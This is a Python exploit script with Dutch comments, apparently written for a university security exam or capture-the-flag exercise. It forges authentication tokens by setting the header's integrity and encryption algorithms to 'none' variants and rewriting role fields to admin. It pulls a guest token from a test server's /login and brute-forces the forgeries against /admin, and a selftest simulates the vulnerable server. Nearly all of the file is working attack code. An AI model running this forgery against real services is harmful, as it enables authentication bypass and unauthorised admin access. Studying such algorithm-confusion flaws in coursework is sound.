#!/usr/bin/env python3
"""
vault_keeper.py - verslaat een token van de vorm  header.blob.tag  (base64url).

KERN:  de HEADER (leesbaar!) zegt welk algoritme de tag/blob gebruikt.
       De server checkt de tag VOLGENS DE HEADER. Dus JIJ bepaalt de check.
       => zet het integriteits-algoritme op "none" -> tag wordt niet gecheckt
       => zet de encryptie op "none" -> jij levert de blob als platte tekst
       Daarna zet je in de blob je rol op admin.

Gebruik tijdens examen:
    python3 vault_keeper.py --url http://cns-test.idlab.uantwerpen.be:50010
  (haalt zelf het guest-token via GET /login, probeert alle forgeries op /admin)
  Of met een token dat je al hebt:
    python3 vault_keeper.py --url http://... --token <header.blob.tag>
"""
import sys, json, base64, itertools, argparse, urllib.request

# ---------- base64url helpers (padding-tolerant) ----------
def b64d(s):
    s = s.encode() if isinstance(s, str) else s
    return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))
def b64e(b):
    b = b.encode() if isinstance(b, str) else b
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

NONES = ["none", "None", "NONE", "", "null"]       # varianten die servers accepteren
ADMINY = {"guest": "admin", "user": "admin", False: True, "false": "true"}

def try_json(b):
    try: return json.loads(b)
    except Exception: return None

def flip_to_admin(obj):
    """Zet in een dict alles wat naar rol/privilege ruikt op admin/true."""
    if not isinstance(obj, dict): return obj
    out = dict(obj)
    for k, v in obj.items():
        kl = str(k).lower()
        if kl in ("role", "user", "usr", "sub", "name", "username"):
            out[k] = "admin"
        if kl in ("admin", "is_admin", "isadmin", "privileged"):
            out[k] = True
        if isinstance(v, str) and v.lower() in ("guest", "user"):
            out[k] = "admin"
    return out

def set_alg_none(header, none_val):
    """Zet elk veld dat op een algoritme lijkt op 'none'."""
    out = dict(header)
    for k, v in header.items():
        kl = str(k).lower()
        if kl in ("alg", "mac", "sig", "tag", "enc", "typ_alg", "integrity", "auth"):
            out[k] = none_val
    return out

def candidates(header_obj, blob_bytes):
    """Genereer forge-kandidaten (header, blob, tag)."""
    blob_json = try_json(blob_bytes)
    admin_blob = flip_to_admin(blob_json) if blob_json else None
    for nv in NONES:
        h = set_alg_none(header_obj, nv)
        # (a) blob was leesbare JSON -> rol flippen, tag leeg
        if admin_blob is not None:
            yield h, json.dumps(admin_blob).encode(), ""
        # (b) blob versleuteld -> probeer enc=none + platte-tekst admin-blob
        yield h, json.dumps({"role": "admin", "user": "admin", "admin": True}).encode(), ""
        # (c) originele blob houden, enkel integriteit uitzetten
        yield h, blob_bytes, ""
        # (d) tag = lege string base64 ipv echt leeg
        yield h, (json.dumps(admin_blob).encode() if admin_blob else blob_bytes), b64e(b"")

def build(header, blob, tag):
    return f"{b64e(json.dumps(header).encode())}.{b64e(blob)}.{tag if isinstance(tag,str) else b64e(tag)}"

def http_get(url, token=None):
    req = urllib.request.Request(url)
    if token: req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def attack(base, token):
    h_b, blob_b, tag_b = token.split(".")
    header = try_json(b64d(h_b)) or {}
    blob = b64d(blob_b)
    print("[*] HEADER :", header)
    print("[*] BLOB   :", try_json(blob) or blob[:64], "...")
    print("[*] TAG    :", tag_b, "\n")
    seen = set()
    for header_f, blob_f, tag_f in candidates(header, blob):
        tok = build(header_f, blob_f, tag_f)
        if tok in seen: continue
        seen.add(tok)
        status, body = http_get(base.rstrip("/") + "/admin", tok)
        if "cns{" in body or status == 200:
            print(f"[+] TREFFER (status {status}) met header {header_f}")
            print("    token:", tok)
            print("    body :", body[:300])
            return
    print("[-] Geen enkele forge werkte; print hierboven de header en pas NONES/velden aan.")

if __name__ == "__main__" and "--selftest" not in sys.argv:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--token")
    a = ap.parse_args()
    tok = a.token
    if not tok:
        st, body = http_get(a.url.rstrip("/") + "/login")
        print("[*] /login:", st, body[:200])
        for part in body.replace('"', " ").replace("'", " ").split():
            if part.count(".") == 2 and len(part) > 20:
                tok = part; break
    print("[*] guest token:", tok, "\n")
    attack(a.url, tok)

# ===================== ZELFTEST (geen netwerk) =====================
if "--selftest" in sys.argv:
    import hmac, hashlib
    SECRET = b"server-secret"
    def make_guest():
        h = {"enc": "AES", "mac": "HS256"}
        blob = json.dumps({"role": "guest"}).encode()
        tag = b64e(hmac.new(SECRET, blob, hashlib.sha256).digest())
        return build(h, blob, tag)
    def server_check(token):              # simuleert de kwetsbare server
        h_b, blob_b, tag_b = token.split(".")
        header = json.loads(b64d(h_b)); blob = b64d(blob_b)
        mac = str(header.get("mac", "")).lower()
        if mac not in ("none", "", "null"):      # <-- header bepaalt de check!
            exp = b64e(hmac.new(SECRET, blob, hashlib.sha256).digest())
            if exp != tag_b: return "integriteit faalt"
        enc = str(header.get("enc", "")).lower()
        data = json.loads(blob) if enc in ("none", "", "null") else {"role": "guest"}
        return "FLAG cns{token_alg_confusion}" if data.get("role") == "admin" else "enkel guest"
    guest = make_guest()
    print("guest ->", server_check(guest))
    header = json.loads(b64d(guest.split(".")[0])); blob = b64d(guest.split(".")[1])
    for h_f, b_f, t_f in candidates(header, blob):
        res = server_check(build(h_f, b_f, t_f))
        if "FLAG" in res:
            print("forge -> ", res, " met header", h_f); break